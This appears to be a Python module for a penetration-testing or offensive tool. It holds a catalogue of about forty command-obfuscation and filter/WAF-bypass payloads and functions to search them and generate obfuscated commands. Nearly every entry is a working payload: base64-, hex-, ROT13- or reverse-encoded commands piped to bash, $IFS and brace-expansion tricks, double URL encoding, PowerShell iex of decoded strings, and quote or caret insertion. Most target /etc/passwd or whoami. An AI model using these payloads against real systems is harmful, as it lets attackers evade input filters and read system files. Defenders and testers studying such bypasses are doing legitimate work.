"""
Obfuscation & Filter/WAF Bypass Technique Database

The tool is intentionally scoped to two things:
  * command obfuscation - transform a command into an equivalent encoded or
    rearranged form;
  * filter / WAF bypass - evade naive string filters and decoders.

General command-injection material (separators, subshells, redirection,
builtins, blind/timing, OS-specific shells) is deliberately excluded.
"""

OBFUSCATION_TECHNIQUES = {
    "command_obfuscation": {
        "name": "Command Obfuscation",
        "description": "Encode, rearrange or disguise a command while preserving its meaning",
        "techniques": [
            {"id": "base64", "name": "Base64 Encoding", "example": "echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash", "description": "Encode the command in base64 and decode it at execution time"},
            {"id": "hex", "name": "Hex Encoding", "example": "echo -e '\\x63\\x61\\x74' | bash", "description": "Represent the command as hex escape sequences"},
            {"id": "rot13", "name": "ROT13", "example": "echo 'png /rfg/cnffjbeq' | tr 'a-z' 'n-za-m' | bash", "description": "Rotate letters by 13 and reverse it with tr"},
            {"id": "reverse", "name": "Reverse String", "example": "echo 'dwp_ssap/cte/ tac' | rev | bash", "description": "Reverse the command string and undo it with rev"},
            {"id": "tr_chars", "name": "Character Translation", "example": "echo 'dbu /fud/qbt' | tr 'b-za' 'a-z' | bash", "description": "Shift every letter by one and shift it back with tr"},
            {"id": "null_bytes", "name": "Null Bytes", "example": "cat /etc/passwd%00", "description": "Terminate a string early in vulnerable C-style parsing"},
            {"id": "comments", "name": "Inline Comments", "example": "cat/**//etc/**/passwd #", "description": "Insert comments to break up recognisable keywords"},
            {"id": "whitespace", "name": "Alternative Whitespace", "example": "cat${IFS}/etc/passwd", "description": "Replace spaces with the internal field separator"},
            {"id": "tab_newline", "name": "Tabs / Newlines", "example": "cat\\t/etc/passwd", "description": "Use tab or newline characters instead of spaces"},
            {"id": "dollar_brace", "name": "Dollar Brace Expansion", "example": "${cat,/etc/passwd}", "description": "Use brace-style expansion to avoid plain command spelling"},
            {"id": "ifs_short", "name": "Short $IFS Separator", "example": "cat$IFS/etc/passwd", "description": "Use the short form of IFS where ${IFS} itself is filtered"},
            {"id": "url_tab", "name": "URL-Encoded Tab (%09)", "example": "cat%09/etc/passwd", "description": "Send a tab as %09 when the server URL-decodes the input"},
            {"id": "case_tr", "name": "Case Manipulation with tr", "example": "$(tr \"[A-Z]\" \"[a-z]\"<<<\"WhOaMi\")", "description": "Mixed-case keyword lowercased at runtime by tr"},
            {"id": "case_bash_lower", "name": "Bash Lowercase Expansion", "example": "$(a=\"WhOaMi\";printf %s \"${a,,}\")", "description": "Lowercase a mixed-case keyword with bash parameter expansion"},
            {"id": "rev_subshell", "name": "Reversed Command in Subshell", "example": "$(rev<<<'imaohw')", "description": "Store the reversed keyword and reverse it back with rev"},
            {"id": "b64_here", "name": "Base64 with Here-String", "example": "bash<<<$(base64 -d<<<Y2F0)", "description": "Decode and execute base64 without using a pipe"},
            {"id": "b64_ps", "name": "PowerShell UTF-16 Base64", "example": "iex \"$([Text.Encoding]::Unicode.GetString(...))\"", "description": "Decode a UTF-16LE base64 string and invoke it with iex"},
            {"id": "hex_xxd", "name": "Hex with xxd", "example": "bash<<<$(xxd -r -p<<<636174)", "description": "Decode a hex string with xxd and execute it via here-string"},
        ]
    },
    "filter_bypass": {
        "name": "Filter & WAF Bypass",
        "description": "Evade naive filters, keyword blocklists and single-pass decoders",
        "techniques": [
            {"id": "case_switch", "name": "Case Switching", "example": "CaT /eTc/PaSsWd", "description": "Randomise capitalisation to defeat case-sensitive regex filters"},
            {"id": "url_encode", "name": "URL Encoding", "example": "cat%20%2Fetc%2Fpasswd", "description": "Percent-encode characters the filter matches on"},
            {"id": "double_encode", "name": "Double URL Encoding", "example": "cat%2520%252Fetc%252Fpasswd", "description": "Encode twice for stacks that decode input more than once"},
            {"id": "unicode", "name": "Unicode / UTF-8", "example": "cat\\u0020/etc/passwd", "description": "Represent characters as Unicode escape sequences"},
            {"id": "hex_inject", "name": "Hex Injection", "example": "cat\\x20/etc/passwd", "description": "Replace spaces and slashes with hex escapes"},
            {"id": "newline_inject", "name": "Newline Injection", "example": "cat\\n/etc/passwd", "description": "Break keywords with literal newline escape sequences"},
            {"id": "comment_inject", "name": "Comment Injection", "example": "cat/**//etc/**/passwd", "description": "Use comment tokens to separate filtered words"},
            {"id": "var_expansion", "name": "Variable Expansion Bypass", "example": "cat$u$IFS/etc$u$IFSpasswd", "description": "Use undefined variables and $IFS as separators"},
            {"id": "brace_bypass", "name": "Brace Expansion Bypass", "example": "{cat,/etc/passwd}", "description": "Use brace expansion to avoid literal spaces"},
            {"id": "subshell_bypass", "name": "Subshell Bypass", "example": "(cat /etc/passwd)", "description": "Wrap the command in parentheses to slip past filters"},
            {"id": "quote_insert", "name": "Single Quote Insertion", "example": "w'h'o'am'i", "description": "Insert single quotes at random positions inside a keyword; shells ignore them"},
            {"id": "double_quote_insert", "name": "Double Quote Insertion", "example": "w\"h\"o\"am\"i", "description": "Insert double quotes at random positions inside a keyword; shells ignore them"},
            {"id": "dollar_at_insert", "name": "$@ Insertion", "example": "who$@ami", "description": "Insert the empty positional parameter inside a keyword"},
            {"id": "backslash_insert", "name": "Backslash Insertion", "example": "w\\ho\\am\\i", "description": "Insert backslashes inside a keyword; bash ignores them"},
            {"id": "caret_insert", "name": "Caret Insertion", "example": "who^ami", "description": "Insert cmd.exe escape carets inside a keyword"},
            {"id": "env_slice", "name": "Environment Variable Slicing", "example": "${PATH:0:1}", "description": "Extract a single slash or semicolon from an environment variable"},
            {"id": "env_substring", "name": "Env Substring Method", "example": "${VAR:start:length} e.g. ${PWD:0:1}", "description": "Extract any required character from a variable by start offset and length"},
            {"id": "pipe_alternative", "name": "Pipe Alternative (Here-String)", "example": "grep 33 <<< $(cat /etc/passwd)", "description": "Replace a filtered | with command substitution and a here-string"},
            {"id": "win_env_slice", "name": "Windows Env Slice", "example": "%HOMEPATH:~6,-11%", "description": "Slice a backslash out of a Windows environment variable"},
            {"id": "ps_env_index", "name": "PowerShell Env Index", "example": "$env:HOMEPATH[0]", "description": "Index a character out of a PowerShell environment variable"},
            {"id": "ascii_shift", "name": "ASCII Character Shifting", "example": "$(tr '!-}' '\"-~'<<<'xcfnv')", "description": "Shift every character by one and decode with tr"},
        ]
    }
}

# Categories for the checklist UI
CATEGORIES = [
    {"id": "command_obfuscation", "label": "Command Obfuscation", "icon": "🎭"},
    {"id": "filter_bypass", "label": "Filter & WAF Bypass", "icon": "🛡️"},
]

DEFAULT_META = {"platform": ["linux", "unix"], "difficulty": "easy", "tags": []}

TECHNIQUE_META = {
    "base64": {"platform": ["linux", "windows", "web"], "difficulty": "easy", "tags": ["encoding", "decoder"]},
    "hex": {"platform": ["linux", "web"], "difficulty": "medium", "tags": ["encoding"]},
    "rot13": {"platform": ["linux"], "difficulty": "medium", "tags": ["encoding", "tr"]},
    "reverse": {"platform": ["linux"], "difficulty": "easy", "tags": ["encoding", "rev"]},
    "tr_chars": {"platform": ["linux"], "difficulty": "medium", "tags": ["encoding", "tr"]},
    "null_bytes": {"platform": ["web", "c"], "difficulty": "hard", "tags": ["legacy", "terminator"]},
    "comments": {"platform": ["linux", "web"], "difficulty": "easy", "tags": ["comments"]},
    "whitespace": {"platform": ["linux"], "difficulty": "medium", "tags": ["expansion", "ifs"]},
    "tab_newline": {"platform": ["linux", "web"], "difficulty": "easy", "tags": ["whitespace"]},
    "dollar_brace": {"platform": ["linux"], "difficulty": "medium", "tags": ["expansion"]},
    "case_switch": {"platform": ["linux", "windows", "web"], "difficulty": "easy", "tags": ["case", "regex"]},
    "url_encode": {"platform": ["web"], "difficulty": "easy", "tags": ["encoding", "web"]},
    "double_encode": {"platform": ["web"], "difficulty": "medium", "tags": ["encoding", "web"]},
    "unicode": {"platform": ["web"], "difficulty": "medium", "tags": ["encoding", "web"]},
    "hex_inject": {"platform": ["web"], "difficulty": "medium", "tags": ["encoding", "web"]},
    "newline_inject": {"platform": ["linux", "web"], "difficulty": "medium", "tags": ["whitespace", "web"]},
    "comment_inject": {"platform": ["linux", "web"], "difficulty": "easy", "tags": ["comments", "web"]},
    "var_expansion": {"platform": ["linux", "web"], "difficulty": "medium", "tags": ["expansion", "ifs"]},
    "brace_bypass": {"platform": ["linux"], "difficulty": "medium", "tags": ["expansion"]},
    "subshell_bypass": {"platform": ["linux"], "difficulty": "easy", "tags": ["grouping"]},
    "ifs_short": {"platform": ["linux"], "difficulty": "easy", "tags": ["expansion", "ifs"]},
    "url_tab": {"platform": ["web"], "difficulty": "easy", "tags": ["web", "whitespace"]},
    "case_tr": {"platform": ["linux"], "difficulty": "medium", "tags": ["case", "tr"]},
    "case_bash_lower": {"platform": ["linux"], "difficulty": "medium", "tags": ["case", "expansion"]},
    "rev_subshell": {"platform": ["linux"], "difficulty": "easy", "tags": ["encoding", "rev"]},
    "b64_here": {"platform": ["linux"], "difficulty": "medium", "tags": ["encoding", "here-string"]},
    "b64_ps": {"platform": ["windows"], "difficulty": "medium", "tags": ["encoding", "powershell"]},
    "hex_xxd": {"platform": ["linux"], "difficulty": "medium", "tags": ["encoding", "xxd"]},
    "quote_insert": {"platform": ["linux", "windows"], "difficulty": "easy", "tags": ["keyword", "quotes"]},
    "double_quote_insert": {"platform": ["linux", "windows"], "difficulty": "easy", "tags": ["keyword", "quotes"]},
    "dollar_at_insert": {"platform": ["linux"], "difficulty": "medium", "tags": ["keyword", "expansion"]},
    "backslash_insert": {"platform": ["linux"], "difficulty": "medium", "tags": ["keyword", "escape"]},
    "caret_insert": {"platform": ["windows"], "difficulty": "easy", "tags": ["keyword", "escape"]},
    "env_slice": {"platform": ["linux"], "difficulty": "hard", "tags": ["environment", "characters"]},
    "env_substring": {"platform": ["linux"], "difficulty": "hard", "tags": ["environment", "characters", "substring"]},
    "pipe_alternative": {"platform": ["linux"], "difficulty": "medium", "tags": ["pipe", "here-string", "filter"]},
    "win_env_slice": {"platform": ["windows"], "difficulty": "hard", "tags": ["environment", "characters"]},
    "ps_env_index": {"platform": ["windows"], "difficulty": "hard", "tags": ["environment", "powershell"]},
    "ascii_shift": {"platform": ["linux"], "difficulty": "hard", "tags": ["encoding", "tr"]},
}


def _enrich(tech: dict, category_id: str, category_name: str) -> dict:
    """Attach category and metadata fields to a technique."""
    meta = TECHNIQUE_META.get(tech["id"], {})
    return {
        **tech,
        "category": category_id,
        "category_name": category_name,
        "platform": list(meta.get("platform", DEFAULT_META["platform"])),
        "difficulty": meta.get("difficulty", DEFAULT_META["difficulty"]),
        "tags": list(meta.get("tags", DEFAULT_META["tags"])),
        "transform_available": tech["id"] in _TRANSFORM_IDS,
    }


_TRANSFORM_IDS = set()


def _sync_transform_ids():
    if not _TRANSFORM_IDS:
        try:
            from .engine import available_technique_ids

            _TRANSFORM_IDS.update(available_technique_ids())
        except Exception:  # pragma: no cover
            pass


def get_all_techniques():
    """All techniques as a flat list with category and metadata."""
    _sync_transform_ids()
    return [
        _enrich(tech, cat_id, cat_data["name"])
        for cat_id, cat_data in OBFUSCATION_TECHNIQUES.items()
        for tech in cat_data["techniques"]
    ]


def get_techniques_by_category(category_id):
    if category_id in OBFUSCATION_TECHNIQUES:
        cat_data = OBFUSCATION_TECHNIQUES[category_id]
        _sync_transform_ids()
        return [_enrich(tech, category_id, cat_data["name"]) for tech in cat_data["techniques"]]
    return []


def get_technique(technique_id):
    _sync_transform_ids()
    for cat_id, cat_data in OBFUSCATION_TECHNIQUES.items():
        for tech in cat_data["techniques"]:
            if tech["id"] == technique_id:
                return _enrich(tech, cat_id, cat_data["name"])
    return None


def get_all_technique_ids():
    return [tech["id"] for tech in get_all_techniques()]


def get_platforms():
    return sorted({p for tech in get_all_techniques() for p in tech["platform"]})


def get_tags():
    return sorted({t for tech in get_all_techniques() for t in tech["tags"]})


def get_stats():
    techniques = get_all_techniques()
    return {
        "categories": len(OBFUSCATION_TECHNIQUES),
        "techniques": len(techniques),
        "transformable": sum(1 for t in techniques if t["transform_available"]),
        "platforms": get_platforms(),
    }


def search_techniques(query=None, category=None, platform=None, tag=None, difficulty=None):
    needle = (query or "").strip().lower()
    results = get_all_techniques()
    if category:
        results = [t for t in results if t["category"] == category]
    if platform:
        results = [t for t in results if platform in t["platform"]]
    if tag:
        results = [t for t in results if tag in t["tags"]]
    if difficulty:
        results = [t for t in results if t["difficulty"] == difficulty]
    if needle:
        results = [
            t for t in results
            if needle in f"{t['name']} {t['description']} {t['example']} {' '.join(t['tags'])}".lower()
        ]
    return results


def generate_obfuscated_command(base_command, selected_techniques, chain=False):
    """Backwards-compatible wrapper around the real transformation engine."""
    from .engine import generate_obfuscated_commands

    return generate_obfuscated_commands(base_command, selected_techniques, chain=chain)
